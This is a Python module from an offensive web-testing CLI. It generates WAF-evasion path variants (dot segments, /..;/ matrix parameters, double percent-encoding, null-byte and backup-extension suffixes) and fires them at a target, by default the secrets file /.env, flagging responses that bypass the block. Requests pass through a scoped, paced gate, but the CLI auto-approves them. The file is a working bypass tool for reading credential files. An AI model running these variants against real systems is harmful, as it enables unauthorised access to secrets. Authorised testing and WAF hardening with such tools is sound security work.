"""WAF evasion helpers: path/dotfile obfuscation variants and signature diffs.

This module never sends a request by itself. ``probe_evasion`` takes a
``ToolExecutor`` (or any object with the same ``execute`` method) so every
probe goes through the normal execution gate: strict URL parsing, host
scope, operator identification header, never-list, RoE, operator policy,
pacing, budgets and the event ledger. Requests use ``http_request`` with
redirects disabled so a 3xx/403 signature stays visible.

The differential compares a plain baseline request against each obfuscated
variant using a response signature (status, body hash, length, content type,
server header, WAF signals). It reports:
- ``bypass_candidate``: baseline blocked, variant not blocked (2xx/3xx)
- ``waf_signature_changed``: both blocked but the block body/signature differs
- ``blocked``: variant blocked
- ``different_status`` / ``different_body``: baseline and variant differ
- ``same`` / ``error``
"""
from __future__ import annotations

import hashlib
import json
import tempfile
from pathlib import Path
from typing import Any
from urllib.parse import urlsplit

MAX_VARIANTS = 64
DEFAULT_PATHS: tuple[str, ...] = ("/.env",)
DEFAULT_MAX_VARIANTS = 24
WAF_BLOCK_STATUSES = frozenset({403, 406, 429, 503})
_MAX_PATH_CHARS = 300


def _normalize_target_path(path: str) -> str:
    raw = str(path or "").strip()
    if not raw:
        raw = "/"
    if not raw.startswith("/"):
        raw = "/" + raw
    if len(raw) > _MAX_PATH_CHARS:
        raw = raw[:_MAX_PATH_CHARS]
    return raw.replace(" ", "%20")


def _split_path(path: str) -> tuple[str, str]:
    """Return (directory prefix, last segment) for '/a/b/.env'."""
    trimmed = path.rstrip("/") or "/"
    if "/" in trimmed[1:]:
        head, _, tail = trimmed.rpartition("/")
        return head, tail
    return "", trimmed.lstrip("/")


def encode_path_segment(segment: str, mode: str = "percent") -> str:
    """Encode one path segment with a WAF-oriented encoding mode."""
    text = str(segment or "")
    if mode == "plain":
        return text
    if mode == "percent":
        return "".join(
            f"%{ord(ch):02x}" if not ch.isalnum() else ch for ch in text)
    if mode == "double-percent":
        return "".join(
            f"%25{ord(ch):02x}" if not ch.isalnum() else ch for ch in text)
    if mode == "mixed-case":
        return "".join(
            ch.upper() if index % 2 == 0 else ch for index, ch in enumerate(text))
    if mode == "upper":
        return text.upper()
    if mode == "percent-first":
        if not text:
            return text
        return f"%{ord(text[0]):02x}" + text[1:]
    if mode == "percent-last":
        if not text:
            return text
        return text[:-1] + f"%{ord(text[-1]):02x}"
    raise ValueError(f"unknown encoding mode: {mode}")


def path_obfuscation_variants(path: str, *,
                               max_variants: int = MAX_VARIANTS
                               ) -> list[dict[str, str]]:
    """Deterministic ordered path/dotfile obfuscation variants for one path.

    Covers the classic WAF-evasion families: dot segments, duplicate and
    trailing slashes, semicolon path parameters, percent encoding (single and
    double), null-byte suffixes, added extensions, case changes and query
    padding. Every variant carries a name, the path, an encoding label and a
    short rationale.
    """
    original = _normalize_target_path(path)
    directory, segment = _split_path(original)
    prefix = directory.rstrip("/")
    entry = f"{prefix}/{segment}" if prefix else f"/{segment}"
    if segment in {"", ".", ".."}:
        return [{"name": "plain", "path": entry, "encoding": "plain",
                 "rationale": "Baseline request"}]
    variants: list[dict[str, str]] = []

    def add(name: str, candidate: str, encoding: str, rationale: str) -> None:
        if not candidate or candidate in {item["path"] for item in variants}:
            return
        variants.append({"name": name, "path": candidate,
                          "encoding": encoding, "rationale": rationale})

    add("plain", entry, "plain", "Baseline request")
    add("dot-segment", f"{prefix}/./{segment}", "dot-segment",
        "Redundant dot segment; some WAF normalizers skip to the next segment")
    add("dot-segment-root", f"/./{entry.lstrip('/')}", "dot-segment",
        "Leading dot segment before the path")
    add("double-slash", f"{prefix}//{segment}", "duplicate-slash",
        "Duplicate slash collapses server-side but may bypass path rules")
    add("trailing-slash", f"{entry}/", "trailing-slash",
        "Trailing slash variant")
    add("trailing-dot", f"{entry}.", "trailing-dot",
        "Trailing dot is stripped on some servers")
    add("trailing-space", f"{entry}%20", "percent-space",
        "Encoded trailing space; some stacks trim it")
    add("trailing-tab", f"{entry}%09", "percent-tab",
        "Encoded trailing tab")
    add("semicolon-dot", f"{prefix}/.;/{segment}", "semicolon-segment",
        "Semicolon path parameter on a dot segment")
    add("semicolon-dotdot", f"{prefix}/..;/{segment}", "semicolon-segment",
        "Matrix-parameter dot-dot segment (article: /..;/env)")
    add("semicolon-suffix", f"{entry};.js", "semicolon-suffix",
        "Path parameter suffix looks like a static asset")
    add("semicolon-param", f"{entry};foo=bar", "semicolon-suffix",
        "Generic path parameter suffix")
    add("percent-dot", f"{prefix}/{encode_path_segment(segment, 'percent-first')}",
        "percent-encoding", "Percent-encoded first character (e.g. %2eenv)")
    add("percent-char", f"{prefix}/{encode_path_segment(segment, 'percent-last')}",
        "percent-encoding", "Percent-encoded last character")
    add("percent-all", f"{prefix}/{encode_path_segment(segment, 'percent')}",
        "percent-encoding", "Every non-alphanumeric character encoded")
    add("double-percent-dot",
        f"{prefix}/{encode_path_segment(segment, 'double-percent')}",
        "double-percent-encoding",
        "Double-encoded segment (e.g. %252eenv) for double-decode gaps")
    add("mixed-case", f"{prefix}/{encode_path_segment(segment, 'mixed-case')}",
        "case", "Mixed-case path segment")
    add("upper-case", f"{prefix}/{encode_path_segment(segment, 'upper')}",
        "case", "Upper-case path segment")
    add("null-byte-txt", f"{entry}%00.txt", "null-byte",
        "Null-byte suffix with a benign extension")
    add("null-byte-jpg", f"{entry}%00.jpg", "null-byte",
        "Null-byte suffix with an image extension")
    add("extension-json", f"{entry}.json", "extension",
        "JSON extension suffix")
    add("extension-bak", f"{entry}.bak", "extension",
        "Backup extension suffix")
    add("extension-old", f"{entry}.old", "extension",
        "Old extension suffix")
    add("extension-tilde", f"{entry}~", "extension",
        "Editor backup tilde suffix")
    add("dot-prefix-stripped",
        f"{prefix}/{segment.lstrip('.')}" if segment.lstrip(".") else entry,
        "strip-dot", "Leading dot removed (article: /env)")
    add("query-debug", f"{entry}?debug=true", "query",
        "Debug query parameter (article: /env?debug=true)")
    add("percent-dot-segment", f"{prefix}/%2e/{segment}",
        "percent-encoding", "Percent-encoded dot segment")
    return variants[:max(1, int(max_variants))]


def variant_url(base_url: str, path: str) -> str:
    """Join an origin/base URL with a path (query kept verbatim)."""
    parsed = urlsplit(str(base_url or ""))
    origin = f"{parsed.scheme}://{parsed.netloc}"
    return origin + (path if path.startswith("/") else "/" + path)


def response_signature(result: dict[str, Any]) -> dict[str, Any]:
    """Extract a comparable signature from one http_request result."""
    headers = result.get("headers") or {}
    content_type = ""
    server = ""
    if isinstance(headers, dict):
        for key, value in headers.items():
            lowered = str(key).lower()
            if lowered == "content-type" and not content_type:
                content_type = str(value)
            elif lowered == "server" and not server:
                server = str(value)
    body = result.get("body")
    body_text = body if isinstance(body, str) else (
        "" if body is None else str(body))
    canary = result.get("_canary") or []
    signals = sorted({
        str(item.get("signal") or "")
        for item in canary if isinstance(item, dict) and item.get("signal")})
    raw_waf = result.get("_waf")
    waf: dict[str, Any] = raw_waf if isinstance(raw_waf, dict) else {}
    status = result.get("status")
    try:
        status_int = int(status) if status is not None else None
    except (TypeError, ValueError):
        status_int = None
    return {
        "status": status_int,
        "error": str(result.get("error") or ""),
        "length": len(body_text),
        "body_sha256": hashlib.sha256(
            body_text.encode("utf-8", "replace")).hexdigest(),
        "content_type": content_type,
        "server": server,
        "waf_signals": signals,
        "waf_vendor": str(waf.get("vendor") or ""),
        "waf_blocked": bool(waf.get("blocked")),
        "waf_action": str(waf.get("action") or ""),
        "evidence_sha256": str(result.get("evidence_sha256") or ""),
    }


def _is_blocked(signature: dict[str, Any]) -> bool:
    if signature.get("waf_blocked"):
        return True
    if "waf_blocking" in (signature.get("waf_signals") or []):
        return True
    return signature.get("status") in WAF_BLOCK_STATUSES


def classify_differential(baseline: dict[str, Any],
                           variant: dict[str, Any]) -> dict[str, Any]:
    """Compare a variant signature against the baseline signature."""
    if variant.get("error"):
        return {"verdict": "error",
                "reasons": [f"request error: {variant['error']}"]}
    base_blocked = _is_blocked(baseline)
    var_blocked = _is_blocked(variant)
    reasons: list[str] = []
    if var_blocked and not base_blocked:
        verdict = "blocked"
        reasons.append("variant is blocked by the WAF while the baseline is not")
    elif base_blocked and not var_blocked:
        verdict = "bypass_candidate"
        reasons.append("baseline is blocked; variant is not blocked")
        reasons.append(f"variant status {variant.get('status')}")
    elif base_blocked and var_blocked:
        if (variant.get("body_sha256") != baseline.get("body_sha256")
                or variant.get("status") != baseline.get("status")
                or variant.get("waf_signals") != baseline.get("waf_signals")):
            verdict = "waf_signature_changed"
            reasons.append("both blocked but status/body/signals differ")
        else:
            verdict = "blocked"
            reasons.append("variant is blocked with the same signature")
    elif variant.get("status") != baseline.get("status"):
        verdict = "different_status"
        reasons.append(
            f"status {baseline.get('status')} -> {variant.get('status')}")
    elif variant.get("body_sha256") != baseline.get("body_sha256"):
        verdict = "different_body"
        reasons.append("same status, different response body")
    else:
        verdict = "same"
        reasons.append("same status and body as baseline")
    return {"verdict": verdict, "reasons": reasons}


def _probe_once(tools: Any, url: str, timeout: float) -> dict[str, Any]:
    return tools.execute("http_request", {
        "method": "GET", "url": url, "follow_redirects": False,
        "timeout": max(1.0, min(float(timeout), 120.0)),
        "_skip_surface_ingest": True,
    }, {"role": "operator"})


def probe_evasion(tools: Any, url: str, *,
                   paths: list[str] | tuple[str, ...] | None = None,
                   max_variants: int = DEFAULT_MAX_VARIANTS,
                   timeout: float = 30.0) -> dict[str, Any]:
    """Probe path/dotfile obfuscation variants through the execution gate.

    ``tools`` is a ``ToolExecutor`` (or compatible object exposing
    ``execute(tool, args, context)``). Every HTTP request goes through the
    normal gate and is recorded in the event store.
    """
    parsed = urlsplit(str(url or ""))
    if parsed.scheme not in {"http", "https"} or not parsed.hostname:
        raise ValueError("waf-evasion requires an absolute http(s) URL")
    target_paths = [str(item) for item in (paths or DEFAULT_PATHS)
                     if isinstance(item, str) and item.strip()][:16]
    if not target_paths:
        target_paths = list(DEFAULT_PATHS)
    cap = max(1, min(int(max_variants), MAX_VARIANTS))
    probes: list[dict[str, Any]] = []
    candidates: list[dict[str, Any]] = []
    baseline_bodies: dict[str, str] = {}
    for path in target_paths:
        variants = path_obfuscation_variants(path, max_variants=cap)
        if not variants:
            continue
        baseline_url = variant_url(url, variants[0]["path"])
        baseline_result = _probe_once(tools, baseline_url, timeout)
        baseline = response_signature(baseline_result)
        raw_body = baseline_result.get("body")
        baseline_bodies[baseline_url] = (
            (raw_body.decode("utf-8", "replace") if isinstance(raw_body, (bytes, bytearray))
             else str(raw_body or ""))[:4096])
        probes.append({
            "path": path, "name": variants[0]["name"],
            "variant_path": variants[0]["path"], "url": baseline_url,
            "encoding": variants[0]["encoding"],
            "rationale": variants[0]["rationale"],
            "signature": baseline, "verdict": "baseline",
            "reasons": ["baseline request"], "evidence_sha256":
                baseline.get("evidence_sha256", ""),
        })
        if baseline.get("error"):
            continue
        for variant in variants[1:]:
            variant_url_value = variant_url(url, variant["path"])
            result = _probe_once(tools, variant_url_value, timeout)
            signature = response_signature(result)
            diff = classify_differential(baseline, signature)
            record = {
                "path": path, "name": variant["name"],
                "variant_path": variant["path"], "url": variant_url_value,
                "encoding": variant["encoding"],
                "rationale": variant["rationale"],
                "signature": signature, "verdict": diff["verdict"],
                "reasons": diff["reasons"],
                "evidence_sha256": signature.get("evidence_sha256", ""),
            }
            probes.append(record)
            if diff["verdict"] in {"bypass_candidate",
                                    "waf_signature_changed"}:
                candidates.append(record)
            if signature.get("error"):
                # Scope denial, pause, kill switch, approval block: stop this
                # path instead of hammering the gate with the same error.
                break
    summary: dict[str, Any] = {
        "probes": len(probes),
        "candidates": len(candidates),
        "verdicts": {},
        "statuses": {},
    }
    for record in probes:
        verdict = str(record.get("verdict") or "")
        summary["verdicts"][verdict] = summary["verdicts"].get(verdict, 0) + 1
        status = record["signature"].get("status")
        key = str(status) if status is not None else "error"
        summary["statuses"][key] = summary["statuses"].get(key, 0) + 1
    from .waf_profiling import classify_waf_response
    baselines = [record for record in probes
                 if record.get("verdict") == "baseline"]
    profiles = []
    for record in baselines:
        signature = record.get("signature") or {}
        profile = classify_waf_response(
            signature.get("status"),
            {"server": signature.get("server", "")},
            baseline_bodies.get(record.get("url", ""), ""),
            vendor=signature.get("waf_vendor", ""))
        if signature.get("waf_blocked"):
            profile = {**profile, "blocked_by_waf": True,
                       "verdict": "BLOCKED_BY_WAF", "safe": False,
                       "undetermined": True,
                       "indicator": profile["indicator"] or "waf_signal"}
        profiles.append(profile)
    blocked_profiles = [item for item in profiles if item["blocked_by_waf"]]
    waf_profile = (blocked_profiles[0] if blocked_profiles else
                   (profiles[0] if profiles else
                    classify_waf_response(None)))
    waf_profile = {
        **waf_profile,
        "blocked_probes": len(blocked_profiles),
        "baseline_probes": len(baselines),
    }
    return {
        "url": url, "paths": target_paths, "max_variants": cap,
        "probes": probes, "candidates": candidates, "summary": summary,
        "waf_profile": waf_profile,
    }


def format_evasion_summary(report: dict[str, Any]) -> list[str]:
    """Human-readable lines for the CLI (numbers are plain integers)."""
    summary = report.get("summary") or {}
    lines = [
        f"waf-evasion: {report.get('url')}",
        f"probes: {summary.get('probes', 0)} "
        f"candidates: {summary.get('candidates', 0)}",
        f"verdicts: {json.dumps(summary.get('verdicts') or {}, sort_keys=True)}",
        f"statuses: {json.dumps(summary.get('statuses') or {}, sort_keys=True)}",
    ]
    for record in report.get("probes") or []:
        signature = record.get("signature") or {}
        lines.append(
            f"  {record.get('verdict', ''):<22} "
            f"status={signature.get('status')} "
            f"len={signature.get('length')} "
            f"name={record.get('name')} path={record.get('variant_path')}")
    return lines


def cmd_waf_evasion(args: Any) -> int:
    """CLI entry point: gates every request through ToolExecutor/http_request."""
    from .network_guard import NetworkGuard
    from .pacing import ProgramGuidelines
    from .store import EventStore
    from .tools import HuntScope, ToolExecutor

    url = str(getattr(args, "url", "") or "")
    parsed = urlsplit(url)
    if parsed.scheme not in {"http", "https"} or not parsed.hostname:
        print("lasr waf-evasion: --url must be an absolute http(s) URL")
        return 2
    hostname = (parsed.hostname or "").lower()
    allow_private = hostname in {"127.0.0.1", "localhost", "::1"}
    guard = NetworkGuard(allow_private=allow_private)
    paths = list(getattr(args, "path", None) or [])
    max_variants = int(getattr(args, "max_variants", DEFAULT_MAX_VARIANTS))
    timeout = float(getattr(args, "timeout", 30.0))
    with tempfile.TemporaryDirectory(prefix="lasr-waf-evasion-") as tmp:
        store = EventStore(Path(tmp) / "waf-evasion.db")
        try:
            tools = ToolExecutor(
                store=store, run_id="waf-evasion", workspace=Path(tmp) / "ws",
                scope=HuntScope.build(url), network_guard=guard,
                approval_mode="auto",
                approver=lambda _request: True,  # operator ran the CLI
                pacing_guidelines=ProgramGuidelines(
                    name="waf-evasion", max_rps=5.0, burst=5,
                    min_delay_ms=0.0, max_retries=0,
                    dedupe_window_seconds=0.0, pause_on_block=False))
            report = probe_evasion(
                tools, url, paths=paths or None,
                max_variants=max_variants, timeout=timeout)
        finally:
            store.close()
    if getattr(args, "json", False):
        print(json.dumps(report, indent=2, sort_keys=True))
        return 0 if not report["summary"].get("candidates") else 1
    for line in format_evasion_summary(report):
        print(line)
    return 0 if not report["summary"].get("candidates") else 1


def add_waf_evasion_parser(sub: Any) -> None:
    parser = sub.add_parser(
        "waf-evasion",
        help="probe path/dotfile obfuscation variants with WAF signature diff")
    parser.add_argument("--url", required=True,
                        help="absolute http(s) target URL")
    parser.add_argument("--path", action="append", default=None,
                        help="path to obfuscate (repeatable; default /.env)")
    parser.add_argument("--max-variants", type=int,
                        default=DEFAULT_MAX_VARIANTS,
                        help="max variants per path")
    parser.add_argument("--timeout", type=float, default=30.0,
                        help="per-request timeout seconds")
    parser.add_argument("--json", action="store_true",
                        help="print JSON instead of the summary table")
